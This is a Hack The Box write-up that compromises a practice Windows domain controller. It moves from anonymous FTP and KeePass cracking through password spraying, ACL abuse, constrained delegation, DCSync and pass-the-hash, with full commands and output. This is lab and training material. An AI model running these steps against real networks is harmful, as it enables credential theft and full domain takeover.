# ReDelegate — Hack The Box Writeup

| Property       | Value                                                                                                                                                                                          |
| -------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Machine**    | ReDelegate                                                                                                                                                                                     |
| **OS**         | Windows Server 2022 (Domain Controller)                                                                                                                                                        |
| **IP**         | 10.129.234.50                                                                                                                                                                                  |
| **Domain**     | redelegate.vl / dc.redelegate.vl                                                                                                                                                               |
| **Difficulty** | Hard                                                                                                                                                                                           |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                                                                                                     |
| **Tags**       | Active Directory, Anonymous FTP, KeePass Cracking, Password Spraying, BloodHound, ACL Abuse, ForceChangePassword, GenericAll, Constrained Delegation (S4U2Self/S4U2Proxy), secretsdump, DCSync |

---

## Summary

ReDelegate is a Hard-difficulty Windows machine and a **full Domain Controller** (`dc.redelegate.vl`) for the domain `redelegate.vl`. The entry is the FTP service allows **anonymous login** and hands us an audit report, a training agenda, and — the real prize — a KeePass database (`Shared.kdbx`). The audit report and training agenda basically tell us the users' password habits ("Weak Passwords", *"SeasonYear!" is not a good password*), so once `rockyou` fails against the KeePass master password we build a small `Season+Year+suffix` wordlist. My first attempt missed `Fall` (I used `Autumn` only), and after adding `Fall` the database pops open with `Fall2024!`. Inside: a pile of service credentials, including a `SQL Guest Access` account.

There was no interesting content of databases and SQLGuest account had restricted privileges (no file read, no command execution).  But it lets us `--rid-brute` the domain straight through SQL and enumerate every user and group. With the password pattern from the training material we spray `Fall2024!` once against all users and hit `Marie.Curie`. We check password policy and after confirming no threshold lockout we spray all users with SeasonYear! combination. Running BloodHound as Marie, the whole domain unfolds: her `Helpdesk` group has **`ForceChangePassword`** over several users. One of them is a member of  the `IT` group  which has **`GenericAll`** over the `FS01$` computer account.

We take the shortest path: `ForceChangePassword` on `Helen.Frost`, who is in `IT` and **Remote Management Users**, so we WinRM in and grab the user flag. We check her privileges and discover `SeEnableDelegationPrivilege`  enabled. From there `GenericAll` over `FS01$` becomes the escalation: flip `TRUSTED_TO_AUTH_FOR_DELEGATION`, set `msDS-AllowedToDelegateTo` to `ldap/dc.redelegate.vl`, then abuse **S4U2Self + S4U2Proxy**. Impersonating `Administrator` fails (the account is marked *sensitive and cannot be delegated*), so we pivot the impersonation to `Ryan.Cooper` — the other Domain Admin — and DCSync the domain. Administrator hash → WinRM → root flag.

It was a fun machine.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.234.50
```

The juicy bits of the output (full scan in `nmap.md`):

```
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 10-20-24  12:11AM                  434 CyberAudit.txt
| 10-20-24  04:14AM                 2622 Shared.kdbx
|_10-20-24  12:26AM                  580 TrainingAgenda.txt
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
636/tcp   open  tcpwrapped
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
...
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

| Port    | State | Service      | Version / Notes                                        |
|:--------|:------|:-------------|:-------------------------------------------------------|
| 21/tcp  | open  | FTP          | Microsoft ftpd — **anonymous login allowed**           |
| 53/tcp  | open  | DNS          | Simple DNS Plus                                        |
| 80/tcp  | open  | HTTP         | Microsoft IIS httpd 10.0 (default page)                |
| 88/tcp  | open  | Kerberos     | Microsoft Windows Kerberos                             |
| 389/tcp | open  | LDAP         | Active Directory (`redelegate.vl`)                     |
| 1433/tcp| open  | MSSQL        | Microsoft SQL Server 2019 RTM                          |
| 3389/tcp| open  | RDP          | Microsoft Terminal Services                            |
| 5985/tcp| open  | WinRM        | Microsoft HTTPAPI 2.0                                  |

> **Theory — This is a Domain Controller:**
> The combination of `53`, `88`, `389`, `464`, `3268`, `9389` and the hostname `DC` (`dc.redelegate.vl`) makes it obvious — this is the **Domain Controller itself**, not a member server. The whole box *is* the domain. That reframes the engagement: we're not looking for local privilege escalation, we're looking to get *into the domain*, because anything that grants domain rights grants this box. The standout finding is the anonymous FTP with three files, one of which is literally a KeePass database.

### 1.2 Web — HTTP 80

```bash
curl -I http://10.129.234.50:80
```

```
HTTP/1.1 200 OK
Content-Length: 703
Content-Type: text/html
Last-Modified: Sat, 19 Oct 2024 09:50:25 GMT
Accept-Ranges: bytes
ETag: "cd7f5c52c22db1:0"
Server: Microsoft-IIS/10.0
```

Just the stock IIS page — nothing custom behind it:

![redelegate — default IIS page](images_writeup/redelegate_iis_default.png)

I also didn't find any subdirectories.
### 1.3 FTP — Anonymous Login

```bash
ftp 10.129.234.50
```

```
Connected to 10.129.234.50.
220 Microsoft FTP Service
Name (10.129.234.50:root): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> ls
229 Entering Extended Passive Mode (|||58966|)
125 Data connection already open; Transfer starting.
10-20-24  12:11AM                  434 CyberAudit.txt
10-20-24  04:14AM                 2622 Shared.kdbx
10-20-24  12:26AM                  580 TrainingAgenda.txt
226 Transfer complete.
```

I pull all three in binary mode (`binary`, then `mget *`). Two text files and a KeePass vault — let's read the intel first.

**`CyberAudit.txt`**

```
EMPLOYEE CYBER AWARENESS TRAINING AGENDA (OCTOBER 2024)

OCTOBER 2024 AUDIT FINDINGS

[!] CyberSecurity Audit findings:

1) Weak User Passwords
2) Excessive Privilege assigned to users
3) Unused Active Directory objects
4) Dangerous Active Directory ACLs

[*] Remediation steps:

1) Prompt users to change their passwords: DONE
2) Check privileges for all users and remove high privileges: DONE
3) Remove unused objects in the domain: IN PROGRESS
4) Recheck ACLs: IN PROGRESS
```

**`TrainingAgenda.txt`**

```
EMPLOYEE CYBER AWARENESS TRAINING AGENDA (OCTOBER 2024)

Friday 4th October  | 14.30 - 16.30 - 53 attendees
"Don't take the bait" - How to better understand phishing emails and what to do when you see one

Friday 11th October | 15.30 - 17.30 - 61 attendees
"Social Media and their dangers" - What happens to what you post online?

Friday 18th October | 11.30 - 13.30 - 7 attendees
"Weak Passwords" - Why "SeasonYear!" is not a good password

Friday 25th October | 9.30 - 12.30 - 29 attendees
"What now?" - Consequences of a cyber attack and how to mitigate them
```

> **Theory — The audit report is a roadmap, the agenda is a password hint:**
> This is the machine telling us its own weaknesses out loud. The audit literally lists *"Weak User Passwords"* and *"Dangerous Active Directory ACLs"* — those two are exactly the two halves of the path (spray, then ACL abuse). And the training agenda gives us the password *format*: *"SeasonYear!" is not a good password* → think `Spring2024!`, `Summer2024!`, `Fall2024!`, `Winter2024!`. The server date is October 2024, so a seasonal password is very plausible. I file `SeasonYear!` away for both the KeePass master password and the domain spray.

---

## 2. Initial Access — Cracking KeePass, then Spraying the Domain

### 2.1 Cracking `Shared.kdbx`

First, convert the vault to a format John understands:

```bash
keepass2john Shared.kdbx > shared_keepass.hash
```

Try the easy route first — `rockyou`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=keepass shared_keepass.hash
```

Nothing. `rockyou` didn't work. That's fine — the training agenda told us the users like `SeasonYear!`, so I build a small target wordlist around that pattern. I generated it with a quick script:

```python
seasons = ["Spring", "Summer", "Autumn", "Winter",
           "spring", "summer", "autumn", "winter",
           "SPRING", "SUMMER", "AUTUMN", "WINTER"]
years = range(2018, 2027)
suffixes = ["!", "!!", "!1", "123!", "@", "#"]

with open("seasons.txt", "w") as f:
    for s in seasons:
        for y in years:
            for suf in suffixes:
                f.write(f"{s}{y}{suf}\n")
```

Run it with a rule set to widen it out:

```bash
john --wordlist=seasons.txt --format=keepass keepass.hash --rule=best64
```

```
Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
Cost 1 (t (rounds)) is 600000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
0g 0:00:00:34 DONE (2026-12-10 14:26) 0g/s 821.9p/s 821.9c/s 821.9C/s AN2026..WR2026
Session completed
```

Already I had a hunch and generated the list with `Autumn` only (I was thinking British-English, and `Fall` slipped my mind). And that, dear reader, is the whole reason it failed.


> **Dead End — the wordlist was the problem, not the pattern:** When a targeted wordlist fails but the pattern feels right, suspect the wordlist *generation*, not the hypothesis. I'd omitted `Fall` (the American equivalent of `Autumn`). This is a classic "my list is incomplete" trap — always sanity-check the coverage of a self-generated list before declaring the theory dead.

Add `Fall` to the list and re-run:

```bash
john --wordlist=seasons.txt --format=keepass keepass.hash
```

```
Fall2024!        (Shared)
1g 0:00:00:00 DONE (2026-12-10 14:50) 1.471g/s 957.4p/s 957.4c/s 957.4C/s WINTER2026!1..FALL2024!
```

**KeePass master password: `Fall2024!`.** The training agenda paid off immediately. Open the vault (KeePassXC locally) and the notes inside are organised into folders:

**Folder IT**

| Service          |    Username    | Password             |
| :--------------- | :------------: | :------------------- |
| FTP              |    FTPUser     | SguPZBKdRyxWzvXRWy6U |
| FS01 Admin       | Administrator  | Spdv41gg4BlBgSYIW1gF |
| WEB01            | WordPressPanel | cn4KOEgsHqvKXPjEnSD9 |
| SQL Guest Access |    SQLGuest    | zDPBpaF4FywlqIv11vii |

**Folder HelpDesk**

| Service | Username | Password |
| :-- | :--: | --|
| KeyFobCombination |  | 22331144 |

**Folder Finance**

| Service          | Username  | Password             |
| :--------------- | :-------: | :------------------- |
| TimesheetManager | Timesheet | hMFS4I0Kj8Rcd62vqi5X |
| Payroll App      |  Payroll  | cVkqz4bCM7kJRSNlgx2G |

> **Theory — Read the vault like an attacker, not a password list:**
> The `FS01 Admin` entry is tempting but the password (`Spdv41gg4BlBgSYIW1gF`) turns out not to be the actual machine password later — good reminder that vault entries can be stale. The most *usable* one is `SQLGuest`, because the box has MSSQL on 1433 and it's a SQL login. The rest (WordPress, Timesheet, Payroll) are services that aren't even exposed on this DC, so they're noise for now. Prioritise credentials that map to a reachable service.

### 2.2 DNS and SMB — Filling in the Domain Info

Nmap already told us the domain is `redelegate.vl`. Confirm the DC records:

AXFR didn't work.

```bash
dig any @10.129.234.50 redelegate.vl
```

```
;; ANSWER SECTION:
redelegate.vl.		600	IN	A	10.129.234.50
redelegate.vl.		3600	IN	NS	dc.redelegate.vl.
redelegate.vl.		3600	IN	SOA	dc.redelegate.vl. hostmaster.redelegate.vl. 125 900 600 86400 3600
redelegate.vl.		600	IN	AAAA	dead:beef::ef93:69bc:eaec:fcd9
redelegate.vl.		600	IN	AAAA	dead:beef::66

;; ADDITIONAL SECTION:
dc.redelegate.vl.	1200	IN	A	10.129.234.50
```

Add it to `/etc/hosts` so all the tooling resolves cleanly:

```bash
echo "10.129.234.50 redelegate.vl dc.redelegate.vl" | sudo tee -a /etc/hosts
```

SMB enumeration without creds — mostly dead, as expected on a hardened DC:

```bash
smbclient -N -L //10.129.234.50
```

```
Anonymous login successful
	Sharename       Type      Comment
	---------       ----      -------
SMB1 disabled -- no workgroup available
```

```bash
nxc smb 10.129.234.50 -u '' -p '' --shares
```

```
SMB  10.129.234.50  445  dc  [*] Windows Server 2022 Build 20348 x64 (name:dc) (domain:redelegate.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.129.234.50  445  dc  [+] redelegate.vl\:
SMB  10.129.234.50  445  dc  [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

Guest is disabled, null auth can't enumerate shares or RID-brute:

```bash
nxc smb 10.129.234.50 -u 'Guest' -p '' --shares   # STATUS_ACCOUNT_DISABLED
nxc smb 10.129.234.50 -u '' -p '' --rid-brute     # STATUS_ACCESS_DENIED
```

> **Reality check:** a DC with signing required and guest disabled is not going to hand us users for free. I kick off `kerbrute` in the background to build a username list *and* I bank on the SQL account from the KeePass to do the hard enumeration for me — SQL often punches straight through to the DC's own user database.

### 2.3 MSSQL — Enumerating the Domain Through SQL

Log in with the `SQLGuest` local account from the vault:

```bash
python3 /opt/impacket/examples/mssqlclient.py redelegate.vl/SQLGuest:zDPBpaF4FywlqIv11vii@10.129.234.50
```

```
[*] Encryption required, switching to TLS
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
SQL (SQLGuest  guest@master)>
```

First look at what we can *do* and what's in there:

```sql
SELECT name FROM master.dbo.sysdatabases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
SELECT table_name FROM information_schema.tables;
```

```
entity_name  subentity_name  permission_name
-----------  --------------  -----------------
server                       CONNECT SQL
server                       VIEW ANY DATABASE
```

Databases are only the system ones (`master`, `tempdb`, `model`, `msdb`) and our server-level perms are just `CONNECT SQL` + `VIEW ANY DATABASE`. I poke around `msdb` looking for anything interesting (backup history, jobs) but every non-system table is empty:

```sql
USE msdb;
SELECT table_name FROM information_schema.tables;
```

> **Dead End — MSSQL data:** The account is read-only and every table that could hold credentials (jobs, backups) is empty. There is nothing to exfiltrate. But the *login* is validated and the SQL service can talk to the DC — so before giving up on it, I use it for what it's actually good at: **`--rid-brute`** through SQL, which is a different code path than SMB and sometimes isn't blocked.

Confirm the same creds work on the MSSQL port with `--local-auth` (it's a local SQL login, not a domain account — important detail):

```bash
nxc smb 10.129.234.50 -u 'SQLGuest' -p 'zDPBpaF4FywlqIv11vii'
# [-] redelegate.vl\SQLGuest:... STATUS_LOGON_FAILURE   ← NOT a domain account

nxc mssql 10.129.234.50 -u 'SQLGuest' -p 'zDPBpaF4FywlqIv11vii' --local-auth
# [+] DC\SQLGuest:zDPBpaF4FywlqIv11vii
```

Now RID brute through the SQL channel:

```bash
nxc mssql 10.129.234.50 -u 'SQLGuest' -p 'zDPBpaF4FywlqIv11vii' --local-auth --rid-brute
```

```
498: REDELEGATE\Enterprise Read-only Domain Controllers
500: WIN-Q13O908QBPG\Administrator
501: REDELEGATE\Guest
502: REDELEGATE\krbtgt
...
1104: REDELEGATE\Christine.Flanders
1105: REDELEGATE\Marie.Curie
1106: REDELEGATE\Helen.Frost
1107: REDELEGATE\Michael.Pontiac
1108: REDELEGATE\Mallory.Roberts
1109: REDELEGATE\James.Dinkleberg
1112: REDELEGATE\Helpdesk
1113: REDELEGATE\IT
1114: REDELEGATE\Finance
1115: REDELEGATE\DnsAdmins
1116: REDELEGATE\DnsUpdateProxy
1117: REDELEGATE\Ryan.Cooper
1119: REDELEGATE\sql_svc
```

I extracted usernames and pasted them into usernames.txt

> **Theory — Why RID-brute via MSSQL works when SMB didn't:** SMB null-auth RID-brute got `STATUS_ACCESS_DENIED`, but the SQL service's own security context can query LSA, so the same RID enumeration succeeds through the `mssql` protocol. Lesson: when one protocol blocks an enumeration, try the *service account* of another protocol — enumeration permissions are per-identity, not per-box.

### 2.4 Password Spraying — `Fall2024!`

We have the username list and the pattern from the training agenda. Before spraying anything, I want the **password policy** so I don't lock out the whole company in one shot. Neither of accounts i possesed - SQLGuest, Guest, smb null session acclowed me to check password policy. First spray the single, highest-probability password (`Fall2024!`) once:

```bash
nxc smb 10.129.234.50 -u usernames.txt -p 'Fall2024!' --continue-on-success
```

```
[-] redelegate.vl\Christine.Flanders:Fall2024! STATUS_LOGON_FAILURE
[+] redelegate.vl\Marie.Curie:Fall2024!
[-] redelegate.vl\Helen.Frost:Fall2024! STATUS_LOGON_FAILURE
[-] redelegate.vl\Michael.Pontiac:Fall2024! STATUS_LOGON_FAILURE
[-] redelegate.vl\Mallory.Roberts:Fall2024! STATUS_ACCOUNT_RESTRICTION
[-] redelegate.vl\James.Dinkleberg:Fall2024! STATUS_LOGON_FAILURE
...
```

**Hit: `Marie.Curie : Fall2024!`.** Same user reuses the KeePass master password as her domain password. Now that we have a valid domain account, dump the real policy:

```bash
nxc smb 10.129.234.50 -u marie.curie -p 'Fall2024!' --pass-pol
```

```
Minimum password length: 7
Password history length: 24
Password Complexity Flags: 000001
Account Lockout Threshold: None
Locked Account Duration: 10 minutes
```

> **Theory — `Account Lockout Threshold: None` is a green light:**
> There is **no lockout**, so spraying is safe here. That's exactly why dumping the policy *before* a big spray matters — with lockout enabled, the single `Fall2024!` pass I did could already have been dangerous. With it confirmed off, I kick off a full seasonal spray in the background (`nxc smb ... -p seasons.txt`) to catch anyone else on a `SeasonYear!` password while I move on to shares and BloodHound. Good hygiene: even with no lockout, keep the spray slow and low.

### 2.5 Shares and BloodHound as `Marie.Curie`

Quick share check (we're a normal user, so this is expected to be boring):

```bash
nxc smb 10.129.234.50 -u marie.curie -p 'Fall2024!' --shares
```

```
Share      Permissions  Remark
ADMIN$                  Remote Admin
C$                      Default share
IPC$       READ         Remote IPC
NETLOGON   READ         Logon server share
SYSVOL     READ         Logon server share
```

Only the default read-only shares. No user-writable share to drop a payload into, no interesting files in `SYSVOL`/`NETLOGON` worth chasing right now.

Let's collect BloodHound data.

```bash
rusthound-ce -d redelegate.vl -u marie.curie -p 'Fall2024!' -i 10.129.234.50 -z
```

No Kerberoastable and no AS-REP-roastable users — so roasting is out. But the ACL picture is where it gets interesting. The interesting users and their group memberships:

| Username           | Groups                      |
| :----------------- | :-------------------------- |
| sql_svc            | -                           |
| James.Dinkleberg   | Finance                     |
| Michael.Pontiac    | Helpdesk                    |
| Helen.Frost        | IT, Remote Management Users |
| Christine.Flanders | Finance                     |

And the outbound ACL edges that actually matter:

| Group    | ACL                 | on who                                                                                    |
| :------- | :------------------ | :---------------------------------------------------------------------------------------- |
| Helpdesk | ForceChangePassword | sql_svc, James.Dinkleberg, Michael.Pontiac, Helen.Frost, Christine.Flanders               |
| IT       | GenericALL          | FS01.REDELEGATE.VL computer account (we have admin pass from Keepass - not yet validated) |

![BloodHound — ACLs overview](images_writeup/bloodhound_acls_overview.png)

![BloodHound — Helpdesk ForceChangePassword edges](images_writeup/bloodhound_helpdesk_forcechangepassword.png)

![BloodHound — IT GenericAll over FS01$](images_writeup/bloodhound_it_genericall_fs01.png)

![BloodHound — shortest path to Domain Admin](images_writeup/bloodhound_shortest_path.png)

> **Theory — Reading BloodHound for the intended path:**
> Marie is in `Helpdesk` → `Helpdesk` has **`ForceChangePassword`** over `Helen.Frost` → `Helen.Frost` is in **`IT`** and in **`Remote Management Users`** (→ WinRM) → `IT` has **`GenericAll`** over **`FS01$`**. So the chain is:
> `Marie.Curie → (Helpdesk) ForceChangePassword → Helen.Frost → (IT) GenericAll → FS01$ → delegation → Domain Admin`.
> This matches the audit's *"Excessive Privilege assigned to users"* and *"Dangerous Active Directory ACLs"* findings almost word for word. `ForceChangePassword` on Helen is the lowest-noise first step because it needs no tooling beyond `bloodyAD` and gives us a real interactive foothold (WinRM), unlike `sql_svc` who we can't log in as directly.

---

## 3. User Access — ForceChangePassword to Helen.Frost

Reset Helen's password through Marie's `ForceChangePassword` right:

```bash
bloodyad -d redelegate.vl -u marie.curie -p 'Fall2024!' --host dc.redelegate.vl --dc-ip 10.129.234.50 set password Helen.Frost 'NewHelenPass123!'
```

```
[+] Password changed successfully!
```

Confirm it works:

```bash
nxc smb 10.129.234.50 -u helen.frost -p 'NewHelenPass123!'
# [+] redelegate.vl\helen.frost:NewHelenPass123!
```

Quick MAQ check while we're at it — not needed here, but good to know we *can't* add a machine account (so this is an CD path, not an RBCD-via-MAQ path):

```bash
nxc ldap 10.129.234.50 -u helen.frost -p 'NewHelenPass123!' -M maq
# MachineAccountQuota: 0
```

Helen is in **Remote Management Users**, so WinRM it is:

```bash
evil-winrm -i 10.129.234.50 -u helen.frost -p 'NewHelenPass123!'
```

```
Info: Connection successful
*Evil-WinRM* PS C:\Users\Helen.Frost\Documents> cd ../desktop
*Evil-WinRM* PS C:\Users\Helen.Frost\desktop> type user.txt
b45715191f0624e23d38078e799f85ae
```

**🚩 User flag obtained.**

---

## 4. Privilege Escalation — GenericAll over `FS01$` → Constrained Delegation → DCSync

### 4.1 Confirming the Delegation Privileges

Helen inherited useful rights via the `IT` group's `GenericAll` over `FS01$`, and her token even carries delegation-related privileges:

```powershell
*Evil-WinRM* PS> whoami /priv
```

```
SeMachineAccountPrivilege     Add workstations to domain            Enabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeEnableDelegationPrivilege   Enable computer and user accounts... Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set        Enabled
```

We have delegation privilege!


> **Theory — `GenericAll` over a computer account = we own the delegation config:**
> `GenericAll` means we can write *any* attribute on `FS01$`. A computer account with `TRUSTED_TO_AUTH_FOR_DELEGATION` (the `TrustedToAuthForDelegation` UAC flag) and an `msDS-AllowedToDelegateTo` SPN becomes a **constrained-delegation** weapon. When `TrustedToAuthForDelegation` is set, the account is allowed to use **protocol transition (S4U2Self)** — it can obtain a service ticket *on behalf of any user* to itself, then **S4U2Proxy** forwards that identity to the allowed target service. That's how we impersonate a Domain Admin without ever knowing their password. `FS01$` starts as `TrustedForConstrainedDelegation: FALSE` with no SPN, so we set both.

Set the two attributes via `bloodyAD`:

```bash
bloodyad -d redelegate.vl -u helen.frost -p 'NewHelenPass123!' --dc-ip 10.129.234.50 add uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
# [+] ['TRUSTED_TO_AUTH_FOR_DELEGATION'] property flags added to FS01$'s userAccountControl

bloodyad -d redelegate.vl -u helen.frost -p 'NewHelenPass123!' --dc-ip 10.129.234.50 set object 'FS01$' msDS-AllowedToDelegateTo -v 'ldap/dc.redelegate.vl'
# [+] FS01$'s msDS-AllowedToDelegateTo has been updated
```
### 4.2 First Attempt — Impersonating `Administrator` (Dead End)

The obvious target to impersonate is `Administrator`. Request a TGT for `FS01$` first (its password isn't the KeePass one — that's stale — so I reset it, since `GenericAll` lets me):

```bash
impacket-getTGT redelegate.vl/'FS01$':'Spdv41gg4BlBgSYIW1gF' -dc-ip 10.129.234.50
# Kerberos SessionError: KDC_ERR_PREAUTH_FAILED   ← vault password is stale (confirmed)
```

```bash
bloodyad -d redelegate.vl -u helen.frost -p 'NewHelenPass123!' --dc-ip 10.129.234.50 set password 'FS01$' 'NewCompuerPass123!'
# [+] Password changed successfully!

impacket-getTGT redelegate.vl/'FS01$':'NewCompuerPass123!' -dc-ip 10.129.234.50
# [*] Saving ticket in FS01$.ccache
```

Now try S4U2Self/S4U2Proxy impersonating `Administrator`:

```bash
impacket-getST -spn ldap/dc.redelegate.vl -impersonate Administrator redelegate.vl/'FS01$':'NewCompuerPass123!' -dc-ip 10.129.234.50
```

```
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[-] Kerberos SessionError: KDC_ERR_BADOPTION(KDC cannot accommodate requested option)
[-] Probably SPN is not allowed to delegate by user FS01$ or initial TGT not forwardable
```

> **Dead End — `Administrator` cannot be delegated:** `KDC_ERR_BADOPTION` here isn't a config mistake on our end — the ticket request is refused because the **Administrator account is marked as *sensitive and cannot be delegated*** (the `NOT_DELEGATED` / "this account is sensitive and cannot be delegated" flag in ADUC). Protected/sensitive accounts are excluded from delegation by design, so S4U2Proxy against them always fails. The lesson: a domain's most privileged account is often *not* the delegatable one — look for the **other** Domain Admin.

![ADUC — Administrator account marked sensitive / not delegated](images_writeup/aduc_administrator_not_delegated.png)

### 4.3 Working Path — Impersonate the *other* Domain Admin, `Ryan.Cooper`

BloodHound shows a second Domain Admin: `Ryan.Cooper`. He isn't marked sensitive, so impersonate him instead:

```bash
impacket-getST -spn ldap/dc.redelegate.vl -impersonate 'ryan.cooper' redelegate.vl/'FS01$':'NewCompuerPass123!' -dc-ip 10.129.234.50
```

```
[*] Getting TGT for user
[*] Impersonating ryan.cooper
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in ryan.cooper@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache
```

It works — we now hold a service ticket that authenticates to `ldap/dc.redelegate.vl` *as* `ryan.cooper`, a Domain Admin. Export it and use it:

```bash
export KRB5CCNAME=$(pwd)/ryan.cooper@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache
```

### 4.4 DCSync → Administrator, then Root Flag

The impersonated identity is a Domain Admin, so we go straight for `DCSync` and pull every hash:

```bash
impacket-secretsdump -k -no-pass dc.redelegate.vl -just-dc
```

```
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ec17f7a2a4d96e177bfd101b94ffc0a7:::
Guest:501:...
krbtgt:502:...:9288173d697316c718bb0f386046b102:::
Christine.Flanders:1104:...
Marie.Curie:1105:...
Helen.Frost:1106:...
Ryan.Cooper:1117:...:062a12325a99a9da55f5070bf9c6fd2a:::
DC$:1002:...:bfdff77d74764b0d4f940b7e9f684a61:::
FS01$:1103:...:866dad33727ab741838c863f61f5c3c2:::
[*] Kerberos keys grabbed
[*] Cleaning up...
```

Take the `Administrator` NT hash and pass-the-hash over WinRM:

```bash
evil-winrm -i 10.129.234.50 -u Administrator -H ec17f7a2a4d96e177bfd101b94ffc0a7
```

```
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> type ../Desktop/root.txt
6b8b02f7a534dfe3a7423ab829296728
```

**🚩 Root flag obtained: `6b8b02f7a534dfe3a7423ab829296728`**

---

## 5. Attack Path Summary

```
         ┌──────────────────────────────────┐
         │   Nmap — Domain Controller       │
         │   anonymous FTP, IIS, MSSQL, LDAP│
         │   domain: redelegate.vl          │
         └───────────────┬──────────────────┘
                         │
         ┌───────────────▼──────────────────┐
         │   FTP (anonymous)                │
         │   CyberAudit.txt / TrainingAgenda│
         │   → hint: "SeasonYear!"          │
         │   → Shared.kdbx                  │
         └───────────────┬──────────────────┘
                         │  keepass2john + john
                         │  rockyou = fail
                         │  seasons.txt (missing Fall = DEAD END)
                         │  add Fall → master = Fall2024!
                         ▼
         ┌──────────────────────────────────┐
         │   KeePass vault opened          │
         │   → SQLGuest:zDPBpaF4FywlqIv11vii│
         └───────────────┬──────────────────┘
                         │  mssqlclient (local SQL login)
                         │  RID-brute via MSSQL → full user list
                         │  spray Fall2024! → Marie.Curie
                         ▼
         ┌──────────────────────────────────┐
         │   Marie.Curie : Fall2024!        │
         │   pass-pol → no lockout          │
         │   BloodHound:                    │
         │   Helpdesk = ForceChangePassword │
         │   IT = GenericAll over FS01$     │
         └───────────────┬──────────────────┘
                         │  ForceChangePassword
                         │  → Helen.Frost (IT + Remote Mgmt Users)
                         │  → WinRM → 🚩 user.txt
                         ▼
         ┌──────────────────────────────────┐
         │   GenericAll over FS01$          │
         │   + TRUSTED_TO_AUTH_FOR_DELEGATION
         │   + msDS-AllowedToDelegateTo     │
         │   S4U2Self + S4U2Proxy           │
         └───────────────┬──────────────────┘
                         │  impersonate Administrator = DEAD END
                         │  (sensitive / cannot be delegated)
                         │  impersonate Ryan.Cooper
                         ▼
         ┌──────────────────────────────────┐
         │   Ticket as Ryan.Cooper (DA)     │
         │   secretsdump -just-dc (DCSync)  │
         │   → Administrator NTLM           │
         │   PtH WinRM → 🚩 root.txt        │
         └──────────────────────────────────┘
```

---

## 6. Tools Used

| Tool                    | Purpose                                                              |
|:------------------------|:---------------------------------------------------------------------|
| **Nmap**                | Full TCP port scan, service/version detection                        |
| **FTP client**          | Anonymous login, pulling `CyberAudit.txt`, `TrainingAgenda.txt`, `Shared.kdbx` |
| **keepass2john / John** | Extracting and cracking the KeePass master password (`Fall2024!`)    |
| **KeePassXC**           | Inspecting the recovered vault (service credentials)                 |
| **NetExec (nxc)**       | SMB/MSSQL enumeration, password policy dump, password spraying       |
| **small MSSQL scripts** | `sysdatabases`, permissions, tables, and `--rid-brute` via MSSQL     |
| **impacket-mssqlclient**| Logging into MSSQL with the local `SQLGuest` account                  |
| **kerbrute**            | Background username enumeration (cross-check for the RID list)       |
| **RustHound-CE**        | BloodHound collection for ACL analysis                               |
| **BloodHound**          | Visualising `ForceChangePassword` / `GenericAll` edges & shortest path |
| **bloodyAD**            | `forceChangePassword`, `add uac`, `set msDS-AllowedToDelegateTo`, reset `FS01$` password |
| **Evil-WinRM**          | WinRM foothold as `Helen.Frost`, then pass-the-hash as `Administrator` |
| **impacket-getTGT**     | Requesting a TGT for the `FS01$` machine account                     |
| **impacket-getST**      | S4U2Self + S4U2Proxy to impersonate `Ryan.Cooper`                    |
| **impacket-secretsdump**| `-just-dc` DCSync to dump domain hashes                              |

---

## 7. Lessons Learned

1. **Anonymous FTP with a KeePass file is a full foothold in the making** — The three files are the whole first act. `Shared.kdbx` alone would be useless without the password hint, and the hint alone would be useless without the vault. The audit and training documents weren't "flavor text" — they were the roadmap (*weak passwords*, *dangerous ACLs*) and the password format. Always read every leaked document carefully; the box practically told us its own weaknesses.

2. **When a targeted wordlist fails, check the wordlist before the theory** — `rockyou` failing is normal. But my own `seasons.txt` failing was a *bug in my generation* — I omitted `Fall` and used only `Autumn`. The pattern was right the whole time; the list was incomplete. Self-generated wordlists must be reviewed for coverage (synonyms, American vs British spellings, casing) before you conclude the hypothesis is dead.

3. **Enumeration permissions are per-identity, not per-host** — SMB null-auth RID-brute was denied, but the same enumeration succeeded through **MSSQL** using the SQL service's own context. A "local" SQL login that isn't even a domain account still let us dump every domain user. When one protocol blocks you, try the same enumeration through another service's identity.

